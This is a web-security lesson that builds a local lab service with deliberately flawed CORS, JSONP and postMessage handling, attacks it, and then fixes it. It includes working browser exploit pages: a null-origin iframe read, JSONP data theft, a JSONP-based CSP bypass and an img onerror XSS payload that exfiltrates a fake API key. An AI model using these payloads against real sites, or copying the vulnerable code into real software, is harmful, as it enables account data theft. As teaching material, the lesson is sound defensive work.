# Lesson 21.15: Cross-origin reads: CORS, JSONP and postMessage

Module 21: Web and API security · about 85 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

On May 21, 2026, CISA added CVE-2025-34291 to its catalog of vulnerabilities exploited in real attacks. NVD's description of the flaw in Langflow, a platform for building AI workflows, reads like a summary of this lesson's first section: an overly permissive CORS configuration, `allow_origins='*'` with `allow_credentials=True`, combined with a refresh token cookie set to `SameSite=None`, let a malicious web page make cross-origin requests that included the user's credentials. The page could obtain fresh tokens for the victim's session, and Langflow's authenticated endpoints include built-in code execution. NVD scored it 8.8.

[The browser security model](21-01_browser-security.md) (Lesson 21.1) showed the rule that keeps one site from reading another, and the two worst ways to switch it off. Real applications get there by subtler routes: an allowlist that matches too much, an old JSONP endpoint nobody removed, a widget that listens for messages from anyone. This lesson builds each one in Northstar's record service, reads Dana's (`dana`) record through it from another page in a real browser, fixes it, and checks what the server and the firewall can see. For two of the three, the honest answer is very little.

## Before you start

- Recall origins, the same-origin policy, CORS with credentials and the lab's headless Firefox from [The browser security model](21-01_browser-security.md) (Lesson 21.1).
- Recall cross-site scripting, output encoding and Content Security Policy from [Cross-site scripting](21-04_xss.md) (Lesson 21.4).
- Recall the ModSecurity firewall with the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9).
- Recall same-site versus cross-site pages, fetch metadata headers and what `SameSite=Lax` withholds from [Redirects, framing and CSRF bypasses](21-14_redirects-framing-and-csrf-bypasses.md) (Lesson 21.14).
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3 and curl, and Firefox ESR, geckodriver and Selenium in `~/m21-venv` from [The browser security model](21-01_browser-security.md) (Lesson 21.1). Nothing new is installed. Check them with the block below; if a command reports `not found` or `No module named`, run the install blocks in [The browser security model](21-01_browser-security.md) (Lesson 21.1) first.

**Linux**

```bash
# Print the Firefox ESR, geckodriver and Selenium versions this lesson drives
firefox-esr --version; ~/m21-venv/bin/geckodriver --version | head -1; ~/m21-venv/bin/python3 -c "import selenium; print('Selenium', selenium.__version__)"
```

```text
Mozilla Firefox 153.6.0esr
geckodriver 0.37.1 (300705c65d1b 2026-07-17 09:25 +0000)
Selenium 4.52.0
```

- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.

The course ran every block on December 3, 2026 in WSL2 Ubuntu 24.04 with Python 3.12.3 and the versions above. Session IDs and times differ on every run. The users, records and keys are made up and labeled `FAKE`. Every service listens on `127.0.0.1` only and stops at the end of its block.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Find a CORS allowlist that trusts too much, read data through it from another page, and fix it with an exact match.
- Explain how JSONP hands data to any page that includes it, and how a JSONP route gets an injected script past a filter and `script-src 'self'`.
- Exploit and fix a `postMessage` listener that writes messages into the page as HTML.
- Say what the server's log and the firewall show of each, and which parts never reach the server.

## CORS allowlists that trust too much

### The problem

The record service on port 21151 serves Dana's record at `/api/records/7` and an internal inventory at `/api/internal`. Its new dashboard runs on port 21152, a different origin, so the service sends CORS headers. Joe Doe (`jdoe`) didn't want to list every port while the dashboard moved around, so the code trusts any origin on its own host, and `null` too, "for testing from files". Maya Patel (`mpatel`) asks who else that lets in.

### Two ways to trust too much

The found service's `cors_allowed` does two things that each sound reasonable.

- **It matches by prefix.** Any origin that starts with `http://127.0.0.1` is allowed. That's every port on the host, and in real deployments it's every page an attacker can host on any of them. A prefix or suffix test on an origin is the same mistake as the redirect checks of the last lesson. OWASP's HTML5 cheat sheet gives its own example: a check for `.owasp.org` that also accepts `owasp.org.attacker.com`.
- **It allows `null`.** The origin of a sandboxed document, and of `data:` and `file:` documents, is serialized as `null`, and MDN's `Access-Control-Allow-Origin` reference warns that any origin can create a hostile document with a `null` origin, so the value should be avoided. That kind of origin, which the browser won't equate with any other, is an opaque origin, and the request carries `Origin: null`. A **null origin** is that serialized value. A page makes one by putting an `<iframe sandbox="allow-scripts">` around its own script.

The inventory route has no sign-in: Joe reasoned that only machines on the lab network can reach it. A browser on that network can, though, and a CORS header that lets a page read the answer turns "only on the network" into "anyone whose page a lab user opens".

![A page a lab user opens asks the inventory route, and cors_allowed trusts too much in two ways: a prefix match on http://127.0.0.1 that allows every port on the host, and allowing the null origin that any page can make with a sandboxed iframe. Only on the network becomes anyone whose page a lab user opens.](assets/21-15-trust-too-much.svg)

### Worked example: who may read

The block makes the lab folder and writes five files. `records_app.py` is the service, `found` or `fixed`. `pages.py` serves three other origins: the dashboard on 21152, a wiki on the same site on 21158, and an attacker's site, opened as `localhost:21159`. `browse.py` signs Dana in to the service in a fresh headless Firefox, opens each page it's given, clicks its button if it has one, and prints what the page shows. `reclog.py` prints the service's log with the CORS decision for each request, in the column `allowed`.

**Linux**

```bash
# Make the lab folder and move into it
mkdir -p ~/m21lab/xorigin && cd ~/m21lab/xorigin
# Write records_app.py: the record service in found or fixed mode, logging every request with its CORS decision
cat > records_app.py <<'PY'
"""Teaching lab: a record service with a CORS API, a JSONP route, a help page and a message-driven widget.
Made-up users and records. Binds to 127.0.0.1 only. Usage: python3 records_app.py found|fixed PORT"""
import html, json, re, secrets, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

MODE, PORT = sys.argv[1], int(sys.argv[2])
DASH = 'http://127.0.0.1:21152'               # the one dashboard that should read the API
SESSIONS = {}
RECORDS = {'dana': {'record': 7, 'owner': 'dana', 'title': 'soil survey plan (made up)', 'api_key': 'nsk-FAKE-dana-7731'}}
INTERNAL = {'hosts': ['build01.lab.test', 'backup02.lab.test'], 'note': 'internal inventory (made up)'}
LOG = open('%s-records.log' % MODE, 'a')
WIDGET = {'found': '''<p>Inbox</p><div id="w">waiting</div><script>
addEventListener("message", e => {
  if (String(e.data).toLowerCase().includes("<script")) return;   // "no scripts"
  document.getElementById("w").innerHTML = e.data;
});</script>''', 'fixed': '''<p>Inbox</p><div id="w">waiting</div><script>
addEventListener("message", e => {
  if (e.origin !== "%s") return;                                  // only the dashboard
  document.getElementById("w").textContent = String(e.data);       // text, never markup
});</script>''' % DASH}


def cors_allowed(origin):
    if MODE == 'found':                     # "our own host, and null for testing from files"
        return origin == 'null' or origin.startswith('http://127.0.0.1')
    return origin == DASH                   # fixed: exactly the dashboard


class Records(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def reply(self, code, body, ctype='application/json', headers=()):
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        for k, v in headers:
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body.encode())
        h = self.headers
        LOG.write(json.dumps({'time': time.strftime('%H:%M:%S'), 'method': self.command, 'path': self.path[:90],
                              'user': self.user, 'status': code, 'origin': h.get('Origin'),
                              'fetch_site': h.get('Sec-Fetch-Site'), 'fetch_dest': h.get('Sec-Fetch-Dest'),
                              'acao': dict(headers).get('Access-Control-Allow-Origin')}) + '\n')
        LOG.flush()

    def do_GET(self):
        url = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        sid = None
        for part in (self.headers.get('Cookie') or '').split(';'):
            name, _, value = part.strip().partition('=')
            if name == 'session' and value in SESSIONS:
                sid = value
        self.user = SESSIONS.get(sid)
        origin = self.headers.get('Origin')
        cors = []
        if origin and cors_allowed(origin):
            cors = [('Access-Control-Allow-Origin', origin), ('Access-Control-Allow-Credentials', 'true')]
        if MODE == 'fixed':
            cors.append(('Vary', 'Origin'))
        if url.path == '/login':
            new = secrets.token_hex(16)
            SESSIONS[new] = 'dana'
            self.user = 'dana'
            return self.reply(200, '<p id="r">signed in</p>', 'text/html',
                              [('Set-Cookie', 'session=%s; Path=/; HttpOnly; SameSite=Lax' % new)])
        if url.path == '/api/internal':          # answers anyone who can reach it: "it's only on the lab network"
            return self.reply(200, json.dumps(INTERNAL), headers=cors)
        if url.path == '/api/records/7':
            if not self.user:
                return self.reply(401, '{"error": "sign in"}', headers=cors)
            record = dict(RECORDS[self.user])
            if MODE == 'fixed':                  # no page needs the key, so the answer leaves it out
                del record['api_key']
            return self.reply(200, json.dumps(record), headers=cors)
        if url.path == '/api/me.js':
            if MODE == 'fixed':
                return self.reply(404, '{"error": "JSONP removed: use the API with CORS"}')
            data = RECORDS.get(self.user, {'signed_in': False})
            return self.reply(200, '%s(%s)' % (q.get('callback', 'show'), json.dumps(data)), 'application/javascript')
        if url.path == '/help':
            term = q.get('q', '')
            shown = html.escape(term) if MODE == 'fixed' else term.replace('<script>', '')
            return self.reply(200, '<p id="r">No help found for: %s</p>' % shown, 'text/html',
                              [('Content-Security-Policy', "script-src 'self'")])
        if url.path == '/widget':
            return self.reply(200, WIDGET[MODE], 'text/html')
        return self.reply(404, '{"error": "not found"}')


ThreadingHTTPServer(('127.0.0.1', PORT), Records).serve_forever()
PY
# Write pages.py: the dashboard on 21152, the same-site wiki on 21158 and the attacker's site on 21159
cat > pages.py <<'PY'
"""Teaching lab: the other pages. 21152 is the dashboard the API trusts; 21158 stands for a wiki on the same site
(127.0.0.1); 21159, opened as localhost:21159, stands for an attacker's site. Made-up content, 127.0.0.1 only.
Usage: python3 pages.py SERVICE_URL"""
import sys, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

S = sys.argv[1]
SHOW = 'function show(t) { document.getElementById("r").textContent = t }'
PAGES = {
    # read record 7 with dana's cookie, through CORS
    '/cors': '<p id="r">wait</p><script>%s; fetch("%s/api/records/7", {credentials: "include"})'
             '.then(r => r.text()).then(t => show("READ " + t)).catch(e => show("BLOCKED " + e))</script>' % (SHOW, S),
    # a sandboxed frame has the origin null; it reads the internal list and hands it to its parent
    '/null': '<p id="r">wait</p><script>%s; addEventListener("message", e => show(e.data))</script>'
             '<iframe sandbox="allow-scripts" srcdoc=\'<script>fetch("%s/api/internal").then(r => r.text())'
             '.then(t => parent.postMessage("READ " + t, "*")).catch(e => parent.postMessage("BLOCKED " + e, "*"))'
             '</script>\'></iframe>' % (SHOW, S),
    # JSONP: the service's script calls our function with dana's data
    '/jsonp': '<p id="r">nothing received</p><script>%s; function steal(d) { show("STOLE " + JSON.stringify(d)) }</script>'
              '<script src="%s/api/me.js?callback=steal"></script>' % (SHOW, S),
    # a click opens the widget in a new window and posts markup to it; the injected code reads record 7 and posts it back
    '/popup': '<p id="r">nothing received</p><button id="go">Open your inbox</button><script>%s;'
              'addEventListener("message", e => show("GOT " + e.data));'
              'document.getElementById("go").onclick = () => { const w = window.open("%s/widget");'
              'setTimeout(() => w.postMessage("<img src=x onerror=\\"fetch(\'/api/records/7\').then(r => r.text())'
              '.then(t => opener.postMessage(t, \'*\'))\\">", "*"), 1500) }</script>' % (SHOW, S),
}


class Pages(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_GET(self):
        body = PAGES.get(self.path.split('?')[0], '<p id="r">page</p>')
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(body.encode())


for port in (21152, 21158, 21159):
    server = ThreadingHTTPServer(('127.0.0.1', port), Pages)
    threading.Thread(target=server.serve_forever, daemon=True).start()
threading.Event().wait()
PY
# Write browse.py: sign dana in, open each page in a fresh headless Firefox and print what it shows
cat > browse.py <<'PY'
"""Teaching lab: sign dana in to the record service in a real headless Firefox (fresh profile), open each page,
click its button if it has one, and print what the page shows (and its title, if it has one).
Usage: browse.py SERVICE_URL PAGE_URL..."""
import os, shutil, sys, time
try:
    from selenium import webdriver
    from selenium.webdriver.firefox.service import Service
except ImportError:
    sys.exit('Selenium not found: run this with ~/m21-venv/bin/python3 (see Lesson 21.1)')
FIREFOX = os.environ.get('FIREFOX') or shutil.which('firefox-esr') or '/usr/bin/firefox-esr'
GECKO = (os.environ.get('GECKODRIVER') or shutil.which('geckodriver')
         or os.path.join(os.path.dirname(sys.executable), 'geckodriver'))
opts = webdriver.FirefoxOptions()
opts.add_argument('-headless')
opts.binary_location = FIREFOX
b = webdriver.Firefox(options=opts, service=Service(GECKO, log_output='/dev/null'))
b.set_page_load_timeout(15)
try:
    for page in sys.argv[2:]:
        b.get(sys.argv[1] + '/login')
        b.get(page)
        time.sleep(1)
        buttons = b.find_elements('id', 'go')
        if buttons:
            buttons[0].click()
            time.sleep(3)
            b.switch_to.window(b.window_handles[0])
        for _ in range(25):
            shown = b.find_element('id', 'r').text
            if shown != 'wait':
                break
            time.sleep(0.2)
        title = ('  | title: ' + b.title) if b.title else ''
        print('%-40s %s%s' % (page.split('//')[1][:40], shown[:150], title[:160]))
finally:
    b.quit()
PY
# Write reclog.py: print the service log one request per line
cat > reclog.py <<'PY'
"""Print a record service log one request per line (teaching tool). Usage: python3 reclog.py LOG [WORD]
With WORD, print only lines whose path contains it."""
import json, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    if len(sys.argv) > 2 and sys.argv[2] not in e['path']:
        continue
    print('%-46s %-5s %s  site=%s dest=%s origin=%s  allowed=%s' % (
        e['path'][:46], e['user'] or '-', e['status'], e['fetch_site'] or '-', e['fetch_dest'] or '-',
        e['origin'] or '-', e['acao'] or '-'))
PY
# Write lab.sh: wait_port, call, enc (URL-encode one value) and B, which runs browse.py with the venv's Python
cat > lab.sh <<'SH'
# Helpers for this lesson: everything on 127.0.0.1.
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 20 "$@"; }
enc() { python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"; }
B="$HOME/m21-venv/bin/python3 browse.py"
SH
# Load the helpers
. ./lab.sh
# Start the found service on 21151 and the other pages in the background
python3 records_app.py found 21151 & APP=$!; python3 pages.py http://127.0.0.1:21151 & PAGES=$!
# Wait until the service and the three pages answer
wait_port 21151; wait_port 21152; wait_port 21158; wait_port 21159
# Read dana's record from the dashboard, the wiki and the attacker's site, then the inventory from a sandboxed frame there
$B http://127.0.0.1:21151 http://127.0.0.1:21152/cors http://127.0.0.1:21158/cors http://localhost:21159/cors http://localhost:21159/null
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Keep a copy of this log for Try it Part 2
cp found-records.log cors.log
# Show the service's log lines for the API
python3 reclog.py found-records.log /api/
```

```text
127.0.0.1:21152/cors                     READ {"record": 7, "owner": "dana", "title": "soil survey plan (made up)", "api_key": "nsk-FAKE-dana-7731"}
127.0.0.1:21158/cors                     READ {"record": 7, "owner": "dana", "title": "soil survey plan (made up)", "api_key": "nsk-FAKE-dana-7731"}
localhost:21159/cors                     BLOCKED TypeError: NetworkError when attempting to fetch resource.
localhost:21159/null                     READ {"hosts": ["build01.lab.test", "backup02.lab.test"], "note": "internal inventory (made up)"}
/api/records/7                                 dana  200  site=same-site dest=empty origin=http://127.0.0.1:21152  allowed=http://127.0.0.1:21152
/api/records/7                                 dana  200  site=same-site dest=empty origin=http://127.0.0.1:21158  allowed=http://127.0.0.1:21158
/api/records/7                                 -     401  site=cross-site dest=empty origin=http://localhost:21159  allowed=-
/api/internal                                  -     200  site=cross-site dest=empty origin=null  allowed=null
```

The dashboard read the record, as intended. So did the wiki, with Dana's `api_key`: the prefix allowed its origin, and because it's on the same site, the `Lax` cookie went with the request. From the attacker's site the read failed for two reasons at once. The origin `http://localhost:21159` doesn't start with `http://127.0.0.1`, and the service saw no session at all (`401`, user `-`). In this Firefox profile, a cross-site `fetch` carried no cookie, and MDN's state partitioning guide explains why: from Firefox 103, cookies in a third-party context are kept in a separate store for each top-level site. The Langflow attack needed a browser that sends the cookie; don't build a defense on any one browser not sending it.

The `null` route needed no cookie. The sandboxed frame on the attacker's site read the internal inventory, because the service answered `null` with `Access-Control-Allow-Origin: null`. The log shows it plainly: origin `null`, `allowed=null`.

### Worked example: an exact match

The fixed `cors_allowed` is one comparison: the origin must equal the dashboard's, character for character. It also sends `Vary: Origin` on every API answer, which MDN advises whenever the allowed origin depends on the request, so a cache doesn't serve one origin's answer to another.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start the fixed service on 21153 and the other pages in the background
python3 records_app.py fixed 21153 & APP=$!; python3 pages.py http://127.0.0.1:21153 & PAGES=$!
# Wait until the service and the three pages answer
wait_port 21153; wait_port 21152; wait_port 21158; wait_port 21159
# Repeat the four reads against the fixed service
$B http://127.0.0.1:21153 http://127.0.0.1:21152/cors http://127.0.0.1:21158/cors http://localhost:21159/cors http://localhost:21159/null
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show the fixed service's log lines for the API
python3 reclog.py fixed-records.log /api/
```

```text
127.0.0.1:21152/cors                     READ {"record": 7, "owner": "dana", "title": "soil survey plan (made up)"}
127.0.0.1:21158/cors                     BLOCKED TypeError: NetworkError when attempting to fetch resource.
localhost:21159/cors                     BLOCKED TypeError: NetworkError when attempting to fetch resource.
localhost:21159/null                     BLOCKED TypeError: NetworkError when attempting to fetch resource.
/api/records/7                                 dana  200  site=same-site dest=empty origin=http://127.0.0.1:21152  allowed=http://127.0.0.1:21152
/api/records/7                                 dana  200  site=same-site dest=empty origin=http://127.0.0.1:21158  allowed=-
/api/records/7                                 -     401  site=cross-site dest=empty origin=http://localhost:21159  allowed=-
/api/internal                                  -     200  site=cross-site dest=empty origin=null  allowed=-
```

Only the dashboard read, and what it read no longer holds Dana's `api_key`. The dashboard shows the title and never needed the key, so the fixed service leaves it out: a page can't leak what it never receives. Notice what the log still shows: the wiki's request reached the service and got a `200` with `dana`'s record in it, and the sandboxed frame got the inventory. The browser threw both answers away because no `Access-Control-Allow-Origin` came back. CORS decides which pages may read; it never decides who may ask. That's why the inventory still needs a sign-in of its own, the subject of [Broken access control](21-03_broken-access-control.md) (Lesson 21.3).

### Check your understanding

1. The found service trusted every origin that started with `http://127.0.0.1`. Which page read Dana's record because of that, and why did her cookie go with the request?
2. Why is allowing `null` worse than it sounds?
3. After the fix, the service still sent Dana's record to the wiki. Why didn't the wiki get to read it?

## JSONP and a filter that misses

### The problem

Before the API had CORS, an older version of the dashboard got Dana's profile from `/api/me.js?callback=show`. The route is still there, because nothing in the service's own pages uses it any more and nobody remembered it. The service's help page has its own history: it echoes the search term back, so Joe added a filter that removes `<script>` and a Content Security Policy of `script-src 'self'`, which lets the page run scripts from the service itself and nothing else.

### A script that carries data

**JSONP** is an old technique for reading data across origins without CORS: the page adds a `<script>` element whose source is an API route, the route answers with JavaScript that calls a function named in the request (`show({...})`), and the page defines that function to receive the data. It works because the same-origin policy has never stopped a page from running a script from another origin. That's also its flaw. Any page can include the route and name its own function, and the request carries whatever cookies the browser sends with a script from that site.

A JSONP route is also a script on the service's own origin whose text the request controls. A Content Security Policy built on an allowlist trusts every script from an allowed source. Google's guide to strict CSP says host allowlists can be bypassed in most configurations, and recommends policies based on nonces or hashes instead. In this lab the bypass is concrete: a page that lets markup in and trusts `'self'` will run the JSONP route with any callback text an attacker writes.

### Worked example: two pages call the route

The wiki and the attacker's site each define `steal` and include `/api/me.js?callback=steal`.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start a fresh found log, the found service on 21151 and the other pages, all in the background
rm -f found-records.log; python3 records_app.py found 21151 & APP=$!; python3 pages.py http://127.0.0.1:21151 & PAGES=$!
# Wait until the service and the two pages answer
wait_port 21151; wait_port 21158; wait_port 21159
# Open the JSONP page on the wiki, then on the attacker's site
$B http://127.0.0.1:21151 http://127.0.0.1:21158/jsonp http://localhost:21159/jsonp
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show the service's log lines for the JSONP route
python3 reclog.py found-records.log /api/me.js
```

```text
127.0.0.1:21158/jsonp                    STOLE {"record":7,"owner":"dana","title":"soil survey plan (made up)","api_key":"nsk-FAKE-dana-7731"}
localhost:21159/jsonp                    STOLE {"signed_in":false}
/api/me.js?callback=steal                      dana  200  site=same-site dest=script origin=-  allowed=-
/api/me.js?callback=steal                      -     200  site=cross-site dest=script origin=-  allowed=-
```

The wiki got Dana's whole record, `api_key` included, with no CORS header at all: `allowed=-` in the log. The attacker's site got `{"signed_in":false}`, because the script request was cross-site and carried no cookie. The log marks each request `dest=script`, which is the tell: an API route fetched as a script by a page on another origin.

### Worked example: past the filter and the policy

The block sends Dana's browser to the help page three times, each with a different search term. The first is a plain `<script>` element. The second is the same in capitals. The third is `<SCRIPT src="/api/me.js?callback=document.title=JSON.stringify"></SCRIPT>`: the JSONP route, called with a "function name" that is really an assignment, so the service answers `document.title=JSON.stringify({...})`.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start the found service on 21151 in the background and wait for it
python3 records_app.py found 21151 & APP=$!; wait_port 21151
# Keep the help page's address in H
H='http://127.0.0.1:21151/help?q='
# Search for a lowercase script, an uppercase script, and an uppercase script that loads the JSONP route
$B http://127.0.0.1:21151 "$H$(enc '<script>document.title="lower"</script>')" "$H$(enc '<SCRIPT>document.title="upper"</SCRIPT>')" "$H$(enc '<SCRIPT src="/api/me.js?callback=document.title=JSON.stringify"></SCRIPT>')"
# Stop the service and wait for it to exit
kill $APP; wait 2>/dev/null
```

```text
127.0.0.1:21151/help?q=%3Cscript%3Edocum No help found for: document.title="lower"
127.0.0.1:21151/help?q=%3CSCRIPT%3Edocum No help found for:
127.0.0.1:21151/help?q=%3CSCRIPT%20src%3 No help found for:  | title: {"record":7,"owner":"dana","title":"soil survey plan (made up)","api_key":"nsk-FAKE-dana-7731"}
```

The filter removed the lowercase tag and left its text on the page. It missed the uppercase tag entirely, because HTML tag names don't care about case and the filter does. That one was stopped by the next layer: Content Security Policy blocked the inline script, and the page shows nothing after the colon. The third got past both. The filter didn't see a lowercase tag, and the policy allowed the script because it came from the service's own origin. The title now holds Dana's record, written by code the attacker chose, running in the service's origin.

### Worked example: encoding, and no JSONP

The fixed service does two things. It encodes the search term with `html.escape`, so markup in it is shown as text, the output encoding of [Cross-site scripting](21-04_xss.md) (Lesson 21.4). And the JSONP route answers `404`: the dashboard reads the API through CORS, so the route has no job left. Removing a route nobody needs closes it for good; a callback name checked against a pattern would have been a second-best fix.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start the fixed service on 21153 and the other pages in the background
python3 records_app.py fixed 21153 & APP=$!; python3 pages.py http://127.0.0.1:21153 & PAGES=$!
# Wait until the service and the wiki answer
wait_port 21153; wait_port 21158
# Keep the fixed help page's address in H
H='http://127.0.0.1:21153/help?q='
# Repeat the wiki's JSONP page and the JSONP search
$B http://127.0.0.1:21153 http://127.0.0.1:21158/jsonp "$H$(enc '<SCRIPT src="/api/me.js?callback=document.title=JSON.stringify"></SCRIPT>')"
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
```

```text
127.0.0.1:21158/jsonp                    nothing received
127.0.0.1:21153/help?q=%3CSCRIPT%20src%3 No help found for: <SCRIPT src="/api/me.js?callback=document.title=JSON.stringify"></SCRIPT>
```

The wiki received nothing, and the help page shows the attacker's markup as harmless text.

### Check your understanding

4. The JSONP route sent no CORS headers. How did the wiki read Dana's record anyway?
5. The uppercase inline script got past the filter. What stopped it, and why didn't that layer stop the third search?
6. Why is removing the JSONP route better than validating the callback name?

## postMessage and DOM-based XSS

### The problem

The service has an inbox widget at `/widget`. The dashboard opens it and sends it text to show with `postMessage`, the browser's way for one window to send a message to another, even across origins. The widget writes each message into the page with `innerHTML`, and Joe's comment in the code says the risk is handled: any message containing `<script` is ignored.

### Messages are input

**postMessage** is a browser method that lets a script in one window send data to another window it has a reference to (a frame, a pop-up, or the window that opened it), even when the two have different origins; the receiving window gets a `message` event with the data and the sender's origin. The message never touches a server. MDN's `postMessage` reference is blunt about the receiving side: any window can send a message to any window it can reach, so a listener must check the sender's `origin` first, and failing to do so enables cross-site scripting attacks. On the sending side it warns to name an exact target origin, never `*`, because a malicious site can change the location of the window without your knowledge.

When a message is written into the page as HTML, the result is **DOM-based XSS**: cross-site scripting where the attacker's input reaches a dangerous sink in the page's own JavaScript (here `innerHTML`) without the server ever putting it in a response. Joe's filter is aimed at the wrong thing. MDN's `innerHTML` reference notes that script elements inserted this way don't run at all, while other markup, such as an `<img>` with an `onerror` handler, does.

### Worked example: a message that reads the record

The attacker's page on `localhost:21159` has a button labeled "Open your inbox". Its click opens the service's widget in a new window, waits a moment, and posts it a message: `<img src=x onerror="...">`. The image fails to load, so the `onerror` code runs in the widget, on the service's origin. It fetches `/api/records/7`, same-origin, and posts the answer back to the window that opened it. `browse.py` clicks the button and reads the attacker's page.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start a fresh found log, the found service on 21151 and the other pages, all in the background
rm -f found-records.log; python3 records_app.py found 21151 & APP=$!; python3 pages.py http://127.0.0.1:21151 & PAGES=$!
# Wait until the service and the attacker's site answer
wait_port 21151; wait_port 21159
# Open the attacker's page and click its button
$B http://127.0.0.1:21151 http://localhost:21159/popup
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show every request the service received after dana signed in
python3 reclog.py found-records.log | grep -v '^/login'
```

```text
localhost:21159/popup                    GOT {"record": 7, "owner": "dana", "title": "soil survey plan (made up)", "api_key": "nsk-FAKE-dana-7731"}
/favicon.ico                                   dana  404  site=same-origin dest=image origin=-  allowed=-
/widget                                        dana  200  site=cross-site dest=document origin=-  allowed=-
/x                                             dana  404  site=same-origin dest=image origin=-  allowed=-
/api/records/7                                 dana  200  site=same-origin dest=empty origin=-  allowed=-
```

The attacker's page, on another site, now holds Dana's record and `api_key`. A new window is a top-level navigation, so Dana's `Lax` cookie went with it, and the injected code's `fetch` was same-origin.

Read the log from the service's side. The widget was opened from `cross-site`, which is normal for a link from anywhere. Then comes `GET /x`, an image that doesn't exist, from the widget's own page: the injected `<img src=x>` asking for its source. Then `/api/records/7`, `same-origin`, with Dana's session, so no CORS decision is logged and no other origin is named. The dashboard's own request looks different: it's `same-site` and carries an `Origin`. No page of the service itself reads that record, so a `same-origin` read of it is a clue. The message itself, the attack, appears nowhere: it went from one window to another inside the browser. On the server, the only trace of the injection is a stray request for `/x`.

### Worked example: check the sender, show text

The fixed widget ignores any message whose `origin` isn't the dashboard's, and it writes the message with `textContent`, which MDN recommends whenever content should be plain text, so it is never parsed as HTML. Either change alone would have stopped this attack. Both together mean a mistake in one still leaves the other.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start the fixed service on 21153 and the other pages in the background
python3 records_app.py fixed 21153 & APP=$!; python3 pages.py http://127.0.0.1:21153 & PAGES=$!
# Wait until the service and the attacker's site answer
wait_port 21153; wait_port 21159
# Repeat the attack against the fixed widget
$B http://127.0.0.1:21153 http://localhost:21159/popup
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
```

```text
localhost:21159/popup                    nothing received
```

The widget ignored the message from `localhost:21159`, so no markup was written, no code ran and nothing came back.

### Worked example: what the firewall sees

The block puts ModSecurity and the Core Rule Set, blocking, at the default paranoia level, in front of the found service on port 21150, and sends this lesson's requests through it with `curl`, adding the `Origin` header a browser would send. A CORS request is sent once with the wiki's origin and once with `null`. The `postMessage` attack can't be sent at all: only the widget's ordinary page load crosses the network.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh waf folder
cd ~/m21lab/xorigin && . ./lab.sh && rm -rf waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21150 in front of the found service, with ModSecurity and the Core Rule Set
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21150
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /records/ http://127.0.0.1:21151/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
